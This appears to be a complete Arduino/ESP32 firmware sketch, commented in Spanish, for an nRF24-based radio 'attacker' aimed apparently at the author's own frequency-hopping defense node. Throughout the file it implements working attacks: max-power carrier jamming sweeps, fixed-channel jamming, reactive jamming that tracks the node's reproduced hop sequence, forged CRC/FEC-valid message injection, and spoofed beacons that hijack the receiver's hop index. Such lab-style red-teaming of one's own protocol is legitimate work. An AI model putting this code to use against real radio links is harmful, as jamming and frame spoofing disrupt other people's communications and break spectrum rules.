// Atacante ARES: tres modos - 1 portadora (barrido 0-76), 2 conejo (inyeccion),
// 3 canales especificos (cicla la lista CANALES mostrando el canal en el display).
// Al arrancar manda la palanca del GPIO 14 (cerrada = portadora, abierta =
// conejo); despues se cambia con el boton B1 (GPIO15) o por serial (1/2/3).
// Cableado del nRF24: SCK=12 MISO=13 MOSI=21 CSN=40 CE=39, VCC a 3V3 con
// 20 uF + 100 nF junto al modulo. Sin modulo conectado el sketch arranca
// igual y lo avisa por el puerto.

#include <Arduino.h>
#define RF24_SPI_SPEED 1000000   // cables largos: 1 MHz en vez de 10
#include <RF24.h>
#include <SPI.h>

static const uint8_t PIN_CE = 39, PIN_CSN = 40, PIN_MODO = 14;
static const uint8_t PIN_B1 = 15;

RF24 radio(PIN_CE, PIN_CSN);
static const byte PIPE[6] = "NODO1";     // direccion de la defensa (trx_node DIRECCION)
static const uint8_t CANALES[] = {5, 15, 25, 35, 45, 55, 65, 75, 76};  // 76: canal actual de la defensa

// Trama 'M' v2 de la defensa (communication-node/trx_node/trx_node.ino +
// fec.h): el conejo ahora se forja como una trama valida que el receptor
// acepta y entrega como mensaje. Radio: canal 76 inicial a 250 kbps.
static const uint8_t FRAME_SIZE = 27, PROTOCOL_VERSION = 2, SYNC_ID = 0x42;
static const uint8_t FEC_IN = 12, FEC_OUT = 21;
static const uint8_t HAMMING[16] = {
    0b0000000, 0b1101001, 0b0101010, 0b1000011,
    0b1001100, 0b0100101, 0b1100110, 0b0001111,
    0b1110000, 0b0011001, 0b1011010, 0b0110011,
    0b0111100, 0b1010101, 0b0010110, 0b1111111};
static uint8_t crc8(const uint8_t *data, int len) {
  uint8_t crc = 0;
  for (int i = 0; i < len; i++) {
    crc ^= data[i];
    for (int bit = 0; bit < 8; bit++)
      crc = (crc & 0x80) ? (uint8_t)((crc << 1) ^ 0x07) : (uint8_t)(crc << 1);
  }
  return crc;
}
static void fec_encode(const uint8_t *in, int in_len, uint8_t *out) {
  int bits_pending = 0;
  uint8_t accumulator = 0;
  int out_pos = 0;
  for (int i = 0; i < in_len; i++) {
    uint8_t nibbles[2] = {(uint8_t)(in[i] >> 4), (uint8_t)(in[i] & 0x0F)};
    for (int n = 0; n < 2; n++) {
      uint8_t code = HAMMING[nibbles[n]];
      for (int b = 6; b >= 0; b--) {
        accumulator = (uint8_t)((accumulator << 1) | ((code >> b) & 1));
        if (++bits_pending == 8) {
          out[out_pos++] = accumulator;
          bits_pending = 0;
          accumulator = 0;
        }
      }
    }
  }
  if (bits_pending > 0) out[out_pos] = (uint8_t)(accumulator << (8 - bits_pending));
}


// Misma tabla de salto que la defensa: LFSR Galois 16 bits (mask 0xB400),
// semilla 1, M=20 canales distintos de 0..124, un paso cada 250 ms.
static uint8_t hop_table[125];
static uint8_t hop_count = 0;
static void build_hop_table() {
  uint16_t state = 1;
  bool seen[125] = {};
  while (hop_count < 20) {
    state = (state >> 1) ^ ((state & 1) ? 0xB400 : 0);
    uint8_t channel = state % 125;
    if (!seen[channel]) {
      seen[channel] = true;
      hop_table[hop_count++] = channel;
    }
  }
}

static uint8_t canalActual = 255;
enum Modo { M_PORTADORA, M_CONEJO, M_CANALES, M_BLOQUEO, M_APAGADO, M_PERSIGUE, M_DIBUJO, M_SECUESTRO };
static Modo modo = M_CONEJO;
static bool estabaPortadora = false, b1Previo = false, bloqIniciado = false,
            persigIniciado = false, secuesIniciado = false;

// Dos displays 5161BS (anodo comun), cada uno con VCC fijo a 3V3 y sus
// propios pines de segmento (resistencia de 100 ohmios por segmento):
// izquierdo en GPIO 4-11 (decenas), derecho en GPIO 1,2,3,41,42,47,16,17
// (unidades). Sin multiplexado: cada display muestra su digito fijo.
// P/C/E: ambos muestran la misma letra.
static const uint8_t SEG_PINES[8] = {4, 5, 6, 7, 8, 9, 10, 11};
static const uint8_t SEG_PINES2[8] = {1, 2, 3, 41, 42, 47, 16, 17};
static const uint8_t DIGITOS[10] = {0b11111100, 0b01100000, 0b11011010, 0b11110010,
                                    0b01100110, 0b10110110, 0b10111110, 0b11100000,
                                    0b11111110, 0b11110110};
static void aplicar_patron(const uint8_t *pines, uint8_t bits) {
  for (uint8_t i = 0; i < 8; i++) {
    bool on = (bits >> (7 - i)) & 1;
    digitalWrite(pines[i], on ? LOW : HIGH);
  }
}
static void display_bits(uint8_t bits) {
  aplicar_patron(SEG_PINES, bits);
  aplicar_patron(SEG_PINES2, bits);
}
// Canal en los dos displays (0-99: los canales van de 0 a 124 y solo
// caben 2 digitos, se muestra el resto modulo 100).
static void mostrar_canal(uint8_t c) {
  uint8_t v = c % 100;  // dos displays: solo se ve 0-99
  aplicar_patron(SEG_PINES, DIGITOS[v / 10]);
  aplicar_patron(SEG_PINES2, DIGITOS[v % 10]);
}
static void display_init() {
  for (uint8_t pin : SEG_PINES) {
    pinMode(pin, OUTPUT);
    digitalWrite(pin, HIGH);
  }
  for (uint8_t pin : SEG_PINES2) {
    pinMode(pin, OUTPUT);
    digitalWrite(pin, HIGH);
  }
}

static void portadora() {
  // Barrido por reloj: solo reconfigura al cambiar de canal, para no
  // encadenar startConstCarrier cada 2 ms
  uint8_t canal = (millis() / 2) % 77;  // barrido completo: canales 0-76 (2400-2476 MHz)
  if (canal == canalActual) return;
  canalActual = canal;
  Serial.printf("portadora en canal %u\n", canal);
  display_bits(0b11001110);  // P = portadora (a b e f g)
  radio.startConstCarrier(RF24_PA_MAX, canal);
}

static void canales_especificos() {
  static unsigned long ultimoPaso = 0;
  static uint8_t idx = 0, canal = CANALES[0];
  unsigned long ahora = millis();
  if (ahora - ultimoPaso >= 1000) {
    ultimoPaso = ahora;
    canal = CANALES[idx % (sizeof(CANALES) / sizeof(CANALES[0]))];
    idx++;
    canalActual = canal;
    Serial.printf("canal especifico %u\n", canal);
    radio.startConstCarrier(RF24_PA_MAX, canal);
  }
  mostrar_canal(canal);
}

// Modo 4: escaneo rapido de su tabla (60 ms por canal). Al oir una trama
// valida se FIJA en ese canal: 800 ms de portadora (bloqueo) + 200 ms de
// escucha (robo) por ciclo. Si deja de oir 15 s, vuelve a escanear.
// Modo 4: portadora fija solo en el canal 76. Se reafirma cada 250 ms (si
// un brownout desconfigura el nRF, vuelve solo) y el punto del display
// parpadea como indicador.
static void bloqueo_escucha() {
  static unsigned long ultimoRefuerzo = 0;
  if (!bloqIniciado) {
    bloqIniciado = true;
    radio.stopConstCarrier();
    radio.powerUp();
    radio.setAutoAck(false);
    radio.setDataRate(RF24_250KBPS);
    radio.setPALevel(RF24_PA_MAX);
    radio.openWritingPipe(PIPE);
    radio.stopListening();
    estabaPortadora = true;  // al salir a conejo hay que rearmar (CW->TX)
    Serial.println("[BLOQUEO] portadora fija en canal 76");
  }
  if (millis() - ultimoRefuerzo >= 5000) {
    ultimoRefuerzo = millis();
    radio.startConstCarrier(RF24_PA_MAX, 76);
  }
  // Muestra el canal que bloquea (76) con el punto parpadeando de actividad.
  aplicar_patron(SEG_PINES, DIGITOS[7]);
  aplicar_patron(SEG_PINES2, DIGITOS[6] | ((millis() / 500) & 1));
}

// Modo 5: persigue el salto. Escucha en toda su secuencia hasta oir una trama
// valida, calcula la fase de su salto y pone portadora en el canal que la
// defensa usa en cada turno (250 ms).
static void perseguir() {
  static bool sincronizado = false;
  static uint8_t scanIdx = 0, idxP = 255;
  static unsigned long ultimoScan = 0, ancla = 0;
  if (!persigIniciado) {
    persigIniciado = true;
    sincronizado = false;
    radio.stopConstCarrier();
    radio.powerUp();
    radio.setCRCLength(RF24_CRC_16);
    radio.setAutoAck(false);
    radio.setDataRate(RF24_250KBPS);
    radio.setPALevel(RF24_PA_MAX);
    radio.openWritingPipe(PIPE);
    radio.openReadingPipe(1, PIPE);
    estabaPortadora = true;  // al salir a conejo hay que rearmar (escucha->TX)
    scanIdx = 0;
    radio.stopListening();
    radio.setChannel(hop_table[0]);
    radio.startListening();
    ultimoScan = millis();
    Serial.println("[PERSIGUE] escuchando para sincronizar");
  }
  if (!sincronizado) {
    if (millis() - ultimoScan >= 120) {
      ultimoScan = millis();
      scanIdx = (scanIdx + 1) % hop_count;
      radio.stopListening();
      radio.setChannel(hop_table[scanIdx]);
      radio.startListening();
    }
    if (radio.available()) {
      uint8_t frame[FRAME_SIZE];
      radio.read(frame, FRAME_SIZE);
      if (frame[0] == PROTOCOL_VERSION && frame[2] == SYNC_ID) {
        sincronizado = true;
        idxP = 255;
        ancla = millis() - (unsigned long)scanIdx * 250UL;
        radio.stopListening();
        Serial.printf("[PERSIGUE] sincronizado en canal %u\n", hop_table[scanIdx]);
      }
    }
    mostrar_canal(hop_table[scanIdx]);
    return;
  }
  uint8_t idx = ((millis() - ancla) / 250) % hop_count;
  if (idx != idxP) {
    idxP = idx;
    radio.startConstCarrier(RF24_PA_MAX, hop_table[idx]);
  }
  mostrar_canal(hop_table[idx]);
}

// Modo 6: pinta un conejo en el espectro. Cada columna es un canal (base 20)
// y cada fila un instante: portadora encendida = pixel. Requiere un SDR o
// analizador de espectro en cascada para verlo; el patron se verifica aqui
// imprimiendolo en ASCII por el puerto.
static const uint8_t CONEJO_IMG[12][16] = {
    {0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0},
    {0,0,0,0,1,1,0,0,0,0,1,1,0,0,0,0},
    {0,0,0,1,1,1,0,0,0,1,1,1,1,0,0,0},
    {0,0,0,1,1,1,0,0,0,1,1,1,1,0,0,0},
    {0,0,0,1,1,1,1,1,1,1,1,1,0,0,0,0},
    {0,0,1,1,1,1,1,1,1,1,1,1,1,1,0,0},
    {0,0,1,1,0,1,1,1,1,1,1,0,1,1,0,0},
    {0,0,1,1,1,1,1,1,1,1,1,1,1,1,0,0},
    {0,0,0,1,1,1,1,1,1,1,1,1,0,0,0,0},
    {0,0,0,0,1,1,1,1,1,1,1,1,0,0,0,0},
    {0,0,0,0,1,1,0,0,0,0,1,1,0,0,0,0},
    {0,0,0,0,1,0,0,0,0,0,0,1,0,0,0,0},
};
static void dibujar_conejo() {
  const uint8_t canalBase = 20, pixelMs = 25;
  bool encendido = false;
  for (uint8_t fila = 0; fila < 12; fila++) {
    for (uint8_t col = 0; col < 16; col++) {
      bool on = CONEJO_IMG[fila][col];
      if (on && !encendido) {
        radio.startConstCarrier(RF24_PA_MAX, canalBase + col);
        encendido = true;
      } else if (!on && encendido) {
        radio.stopConstCarrier();
        encendido = false;
      }
      delay(pixelMs);
    }
    if (encendido) {
      radio.stopConstCarrier();
      encendido = false;
    }
  }
}

// Modo 7: secuestro de baliza. Forja tramas 'S' (baliza de borde) con un
// indice fijo: su receptor adopta ese hop_index y corrige la fase contra
// nosotros (trx_node.ino, receive_fhss). Luego ponemos portadora en ese
// canal. Ciclo: 2 s de balizas falsas + 4 s de bloqueo.
static void secuestro() {
  static unsigned long inicio = 0, ultimaBaliza = 0, ultimoRefuerzo = 0;
  static bool enPortadora = false;
  const uint8_t objetivo = 0;              // indice en la tabla de la defensa
  uint8_t canalObj = hop_table[objetivo];   // semilla 1, M 20 -> canal 80
  if (!secuesIniciado) {
    secuesIniciado = true;
    inicio = millis();
    radio.stopConstCarrier();
    radio.powerUp();
    radio.setCRCLength(RF24_CRC_16);
    radio.setAutoAck(false);
    radio.setDataRate(RF24_250KBPS);
    radio.setPALevel(RF24_PA_MAX);
    radio.openWritingPipe(PIPE);
    radio.stopListening();
    enPortadora = false;
    Serial.printf("[SECUESTRO] forzando su indice %u (canal %u)\n", objetivo, canalObj);
  }
  bool faseBalizas = (millis() - inicio) % 6000 < 2000;
  if (faseBalizas) {
    if (enPortadora) {           // salir de la portadora para poder transmitir
      radio.stopConstCarrier();
      radio.powerUp();
      radio.stopListening();
      enPortadora = false;
    }
    // barre su tabla completa: la baliza falsa se manda en cada canal, asi
    // la oyen sin importar en cual esten
    static uint8_t barrido = 0;
    if (millis() - ultimaBaliza >= 20) {
      ultimaBaliza = millis();
      barrido = (barrido + 1) % hop_count;
      radio.stopListening();
      radio.setChannel(hop_table[barrido]);
      uint8_t frame[FRAME_SIZE] = {0};
      frame[0] = PROTOCOL_VERSION;
      frame[1] = objetivo;       // indice que su receptor adopta
      frame[2] = SYNC_ID;
      frame[3] = 'S';
      frame[4] = 0;              // baliza de borde: re-adopta indice y fase
      radio.writeFast(frame, FRAME_SIZE);
      (void)radio.txStandBy(20);
    }
  } else if (millis() - ultimoRefuerzo >= 250) {
    ultimoRefuerzo = millis();
    radio.startConstCarrier(RF24_PA_MAX, canalObj);
    enPortadora = true;
  }
  mostrar_canal(canalObj);
}
static void fijar_modo(Modo m) {
  if (m == modo) return;
  modo = m;
  canalActual = 255;
  if (m == M_BLOQUEO) bloqIniciado = false;
  if (m == M_PERSIGUE) persigIniciado = false;
  if (m == M_SECUESTRO) secuesIniciado = false;
  Serial.printf("MODO %s\n", m == M_PORTADORA ? "portadora" : m == M_CONEJO ? "conejo" : m == M_CANALES ? "canales especificos" : m == M_BLOQUEO ? "bloqueo fijo 76" : m == M_PERSIGUE ? "persiguiendo su salto" : m == M_DIBUJO ? "dibujando el conejo" : m == M_SECUESTRO ? "secuestro de baliza" : "radio apagada");
}

static void revisar_selector() {
  while (Serial.available() > 0) {
    char c = (char)Serial.read();
    if (c == '1') fijar_modo(M_PORTADORA);
    else if (c == '2') fijar_modo(M_CONEJO);
    else if (c == '3') fijar_modo(M_CANALES);
    else if (c == '4') fijar_modo(M_BLOQUEO);
    else if (c == '0') fijar_modo(M_APAGADO);
    else if (c == '5') fijar_modo(M_PERSIGUE);
    else if (c == '6') fijar_modo(M_DIBUJO);
    else if (c == '7') fijar_modo(M_SECUESTRO);
  }
  bool b1 = digitalRead(PIN_B1) == LOW;
  static unsigned long ultimoB1 = 0;
  if (b1 && !b1Previo && millis() - ultimoB1 > 250) {
    ultimoB1 = millis();
    fijar_modo((Modo)((modo + 1) % 8));
  }
  b1Previo = b1;
}

static void inyectar() {
  static unsigned long ultimo = 0;
  if (millis() - ultimo < 20) return;
  ultimo = millis();
  // Sigue la tabla de salto de la defensa (un paso cada 250 ms) y de
  // paso visita el canal 76 fijo, donde la defensa arranca sin saltar.
  static uint8_t ultimoIdx = 255;
  uint8_t idx = (millis() / 250) % (hop_count + 1);
  uint8_t canal = idx == hop_count ? 76 : hop_table[idx];
  if (idx != ultimoIdx) {
    ultimoIdx = idx;
    radio.setChannel(canal);
  }
  // Trama 'M' valida (version/SYNC_ID/FEC/CRC): la defensa la entrega
  // como mensaje; sin esto, el texto plano ni siquiera se recibia.
  static uint8_t seq = 0;
  uint8_t payload[FEC_IN] = {0};
  payload[0] = 6;
  memcpy(&payload[1], "conejo", 6);
  uint8_t frame[FRAME_SIZE] = {0};
  frame[0] = PROTOCOL_VERSION;
  frame[1] = seq++;
  frame[2] = SYNC_ID;
  frame[3] = 'M';
  frame[4] = FEC_OUT;
  fec_encode(payload, FEC_IN, &frame[5]);
  frame[26] = crc8(&frame[5], FEC_OUT);
  radio.writeFast(frame, FRAME_SIZE);
  bool ok = radio.txStandBy(250);
  display_bits(0b10011100);  // C = conejo
  Serial.printf("inyecta en canal %u: %s\n", canal,
                ok ? "transmitido" : "fallo TX/timeout");
}

void setup() {
  Serial.begin(115200);
  delay(300);
  pinMode(PIN_MODO, INPUT_PULLUP);
  display_init();
  display_bits(0b11111111);  // autotest: todos los segmentos 1,5 s
  delay(1500);
  display_bits(0);
  build_hop_table();
  pinMode(PIN_B1, INPUT_PULLUP);
  // Arranca bloqueando (portadora en 76): el conejo solo si se pide con 2
  // o con el boton B1, nunca como mecanismo de bloqueo.
  modo = M_BLOQUEO;
  // Con pull-up interna: 1 = MISO libre (flotante), 0 = pegada a GND
  pinMode(13, INPUT_PULLUP);
  delay(2);
  Serial.printf("MISO en reposo: %d (1 = libre, 0 = a GND)\n", digitalRead(13));
  // RGB del devkit (WS2812 en 48 o 38): en bajo se queda apagado
  pinMode(48, OUTPUT); digitalWrite(48, LOW);
  pinMode(38, OUTPUT); digitalWrite(38, LOW);
  SPI.begin(12, 13, 21, 40);             // pines propios: 10 y 11 los usa el display
  delay(100);                           // el modulo necesita asentarse tras encender
  if (!radio.begin()) {
    Serial.println("nRF24 no responde: revisa SPI, CE y CSN");
    display_bits(0b10011110);  // E = nRF no responde
    // Lectura cruda del registro STATUS: distingue cable de modulo muerto
    SPI.beginTransaction(SPISettings(1000000, MSBFIRST, SPI_MODE0));
    pinMode(PIN_CSN, OUTPUT);
    auto leer = [](uint8_t reg) {          // una transaccion por registro
      digitalWrite(PIN_CSN, LOW);
      SPI.transfer(reg & 0x1F);
      uint8_t v = SPI.transfer(0xFF);
      digitalWrite(PIN_CSN, HIGH);
      return v;
    };
    uint8_t st = leer(0x07), cfg = leer(0x00), rf = leer(0x06);
    SPI.endTransaction();
    Serial.printf("registros: STATUS=0x%02X CONFIG=0x%02X RF=0x%02X\n", st, cfg, rf);
    Serial.println("un nRF sano da STATUS=0x0E CONFIG=0x08 RF=0x0E");
    return;
  }
  // El reset no limpia RF_SETUP: si quedaron CONT_WAVE/PLL_LOCK de un modo
  // portadora previo, el TX normal falla. stopConstCarrier() los borra.
  radio.stopConstCarrier();
  radio.powerUp();  // stopConstCarrier hace powerDown: reactivar antes de TX
  radio.setAutoAck(false);
  radio.setDataRate(RF24_250KBPS);  // ritmo de la defensa (trx_node current_dr)
  radio.setPALevel(RF24_PA_MAX);   // el modulo pelado consume poco: 20 uF bastan
  radio.openWritingPipe(PIPE);
  radio.stopListening();
  SPI.beginTransaction(SPISettings(1000000, MSBFIRST, SPI_MODE0));
  pinMode(PIN_CSN, OUTPUT);
  auto leerReg = [](uint8_t reg) -> uint8_t {
    digitalWrite(PIN_CSN, LOW);
    SPI.transfer(reg & 0x7F);
    uint8_t v = SPI.transfer(0xFF);
    digitalWrite(PIN_CSN, HIGH);
    return v;
  };
  Serial.printf("regs STATUS=0x%02X CONFIG=0x%02X RF=0x%02X CH=%02X FIFO=0x%02X\n",
                leerReg(0x07), leerReg(0x00), leerReg(0x06), leerReg(0x05), leerReg(0x17));
  SPI.endTransaction();
  Serial.println("atacante listo: 1=portadora 2=conejo 3=canales 4=bloqueo+escucha (o boton B1)");
}

void loop() {
  revisar_selector();
  if (modo == M_PORTADORA) {
    portadora();
    estabaPortadora = true;
    return;
  }
  if (modo == M_CANALES) {
    canales_especificos();
    estabaPortadora = true;  // hay portadora activa: hay que rearmar al salir
    return;
  }
  if (modo == M_APAGADO) {
    static bool apagada = false;
    if (!apagada) {
      apagada = true;
      radio.stopConstCarrier();
      radio.powerDown();
      display_bits(0);
      Serial.println("[APAGADO] radio en powerDown");
    }
    estabaPortadora = true;  // al salir, el rearme la vuelve a encender
    return;
  }
  static bool apagada = false;
  if (apagada) {
    apagada = false;
    radio.powerUp();
  }
  if (modo == M_BLOQUEO) {
    bloqueo_escucha();
    return;
  }
  if (modo == M_PERSIGUE) {
    perseguir();
    return;
  }
  if (modo == M_DIBUJO) {
    dibujar_conejo();
    static bool mostrado = false;
    if (!mostrado) {  // el mapa ASCII una sola vez para verificar el patron
      mostrado = true;
      for (uint8_t f = 0; f < 12; f++) {
        for (uint8_t c = 0; c < 16; c++) Serial.print(CONEJO_IMG[f][c] ? '#' : '.');
        Serial.println();
      }
      Serial.println("[DIBUJO] conejo pintado en canales 20-35, 25 ms por pixel");
    }
    delay(1000);
    return;
  }
  if (modo == M_SECUESTRO) {
    secuestro();
    return;
  }
  if (estabaPortadora) {                  // saliendo de un modo con portadora
    radio.stopConstCarrier();
    radio.powerUp();
    radio.setCRCLength(RF24_CRC_16);
    radio.setAutoAck(false);
    radio.setDataRate(RF24_250KBPS);
    radio.setPALevel(RF24_PA_MAX);
    radio.openWritingPipe(PIPE);
    radio.stopListening();
    estabaPortadora = false;
    canalActual = 255;
    Serial.println("radio rearmada");
  }
  inyectar();
}
